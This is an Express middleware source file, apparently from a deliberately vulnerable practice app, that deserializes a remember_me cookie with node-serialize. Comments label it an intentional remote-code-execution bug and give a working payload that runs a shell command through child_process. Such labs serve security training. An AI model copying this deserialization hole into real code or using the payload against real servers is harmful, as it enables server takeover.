const db = require('../db');

// BUG-23: Deserialization RCE via node-serialize 0.0.4
// The remember_me cookie is base64-decoded then deserialized.
// node-serialize allows serializing functions; deserializing an IIFE executes code.
//
// To generate an RCE payload:
//   const s = require('node-serialize');
//   const payload = s.serialize({ user_id: "_$$ND_FUNC$$_function(){require('child_process').execSync('id>/tmp/pwned')}()" });
//   const cookie = Buffer.from(payload).toString('base64');
//   // Set as remember_me cookie

let nodeSerialize;
try { nodeSerialize = require('node-serialize'); } catch (_) {}

module.exports = async (req, res, next) => {
  if (!nodeSerialize || !req.cookies.remember_me || req.session.user) return next();
  try {
    const decoded = Buffer.from(req.cookies.remember_me, 'base64').toString('utf8');
    const data = nodeSerialize.unserialize(decoded); // RCE trigger
    if (data && typeof data.user_id === 'number') {
      const user = await db.fetch('SELECT * FROM users WHERE id = ?', [data.user_id]);
      if (user) req.session.user = { id: user.id, username: user.username, email: user.email, display_name: user.display_name, role: user.role, avatar: user.avatar };
    }
  } catch (_) {}
  next();
};
